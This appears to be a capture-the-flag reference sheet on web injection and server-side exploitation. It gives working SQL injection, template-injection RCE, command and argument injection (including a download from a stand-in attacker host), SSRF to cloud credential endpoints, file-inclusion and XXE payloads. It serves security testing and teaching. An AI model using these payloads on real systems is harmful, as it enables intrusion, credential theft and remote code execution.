# Injection & Server-Side Exploitation

Use when a request parameter, header, filename, or template reaches a sink. Confirm one class at a time and keep the
proof in the transcript — a reflected payload is not an exploit until it changes server state or reads protected data.

## Fast triage

```bash
curl -sS 'http://T/?id=1%20AND%201=1' -o /dev/null -w '%{http_code} %{size_download}\n'
curl -sS 'http://T/?id=1%20AND%201=2' -o /dev/null -w '%{http_code} %{size_download}\n'   # size delta = candidate
curl -sS 'http://T/?q={{7*7}}'      # 49 in the body = template evaluation
curl -sS 'http://T/?file=....//....//etc/passwd'
```

## SQL injection

- **Union:** find column count with `ORDER BY n` until the error flips, then `UNION SELECT` with matching types; echo
  the marker in a rendered field.
- **Boolean blind:** compare a true and a false predicate on the same parameter and diff status, length, or timing.
  Automate with `sqlmap -u URL --batch --level 3 --risk 2` only after a manual candidate exists.
- **Time blind:** dialect-specific sleeps — MySQL `SLEEP(3)`, PostgreSQL `pg_sleep(3)`, MSSQL `WAITFOR DELAY`, SQLite
  has none (use a heavy recursive CTE instead).
- **Second order:** the injection point is a stored value read back by an admin view; the payload must survive
  storage and re-parsing.
- **Dialect tells:** `information_schema` (MySQL/MSSQL/PostgreSQL), `sqlite_master` (SQLite), `dual` (Oracle), string
  concatenation `||` vs `+` vs `CONCAT`.
- **WAF bypass:** keyword case/comment splits (`UN/**/ION`), URL and double-URL encoding, `CHAR()` construction,
  `information_schema` alternatives, and JSON/XML parameter wrapping.

## Server-side template injection

| Engine | Probe | RCE path |
| :--- | :--- | :--- |
| Jinja2 | `{{7*7}}` -> 49 | `{{cycler.__init__.__globals__.os.popen('id').read()}}`, `{{config}}`, `{{lipsum.__globals__}}` |
| Twig | `{{7*7}}` -> 49 | `{{_self.env.registerUndefinedFilterCallback('system')}}`, `{{['id']|map('system')|join}}` |
| Freemarker | `${7*7}` -> 49 | `<#assign ex='freemarker.template.utility.Execute'?new()>${ex('id')}` |
| Smarty | `{7*7}` -> 49 | `{system('id')}`, `{php}` blocks on old versions |
| ERB/EJS | `<%= 7*7 %>` -> 49 | Ruby/JS escapes inside the expression context |

Sandboxed Jinja (Flask `SandboxedEnvironment`) blocks `__globals__`; look for `attr`, `format_map`, `%`-formatting,
`request.application.__globals__`, or a reachable `os` module through an imported object.

## Command injection and argument injection

- Separators: `;`, `&&`, `||`, newline, backticks, `$()`, `%0a`. Filtered spaces: `${IFS}`, `$IFS$9`, `<`, `%09`.
- Wildcard and brace expansion when the shell path is quoted oddly: `cat /etc/passw?`, `cat /etc/pass{w,d}`.
- **Argument injection** (no shell): a value passed to `curl`, `tar`, `git`, `rsync`, or `ffmpeg` can add flags —
  `curl -o /var/www/x http://attacker/` writes a file, `tar --checkpoint-action=exec=sh` runs code, `git -c
  core.pager=id log` executes.

## SSRF

- Reach: `127.0.0.1`, `localhost`, `[::1]`, `0.0.0.0`, decimal/octal IPs (`2130706433`, `0177.0.0.1`), and DNS names
  that resolve internally.
- Cloud metadata: `http://169.254.169.254/latest/meta-data/iam/security-credentials/` (AWS),
  `http://metadata.google.internal/computeMetadata/v1/` (GCP, needs `Metadata-Flavor: Google`).
- Protocol pivots: `gopher://host:6379/_<redis RESP>` for Redis, `gopher://host:3306/_` for MySQL, `dict://` for
  service banners; `file://` when the client supports it.
- Redirect and parser bypasses: a 302 you control, `@`-userinfo, `#` fragments, and mixed-case schemes.
- Blind SSRF: compare response time and status for open vs closed ports; use Interactsh or an external collaborator
  for out-of-band confirmation.

## Path traversal and local file inclusion

- Encodings: `../` -> `%2e%2e%2f`, `..%252f`, `....//`, `%c0%af` on old IIS. Strip one layer at a time and note which
  survives.
- PHP wrappers: `php://filter/convert.base64-encode/resource=index.php` reads source; `data://`, `phar://`, and
  `zip://` become code paths when an upload exists.
- Log poisoning: write PHP into `User-Agent`, then include `/var/log/apache2/access.log`.
- `/proc/self/environ` and `/proc/self/cmdline` for secrets in the environment.

## XXE and deserialization

- Classic XXE: `<!ENTITY x SYSTEM 'file:///etc/passwd'>` inside a DOCTYPE the parser accepts; SVG, DOCX, XLSX and
  SOAP bodies are the usual carriers.
- Blind/OOB XXE: external parameter entity to an attacker-controlled DTD, then exfiltrate through a nested request.
- Deserialization: Java (ysoserial gadget chains, `rO0AB` base64 magic), PHP (`O:`/`a:` payloads, phpggc), Python
  pickle (`cos\nsystem` opcodes — `pickle_forge.py disasm` shows the stack), Ruby Marshal, and YAML `!!python/object`.
- Distinguish *decode* from *instantiate*: a value that only decodes is not exploitable.

## Discipline

- One class per hypothesis; record the exact request, the exact response difference, and the sink reached.
- A payload that returns 500 proves a parser error, not an exploit. Escalate to data read or command output before
  you claim the class.
- Keep every request in a replayable file (`requests.http` or a curl script) so the writeup can re-run it.

Sources: topic coverage informed by SeaOf0/dsh-redteam-model `modes/ctf-solver/refs/ctf-web` (MIT); distilled,
shortened and rewritten for this repository's 150-line reference budget.
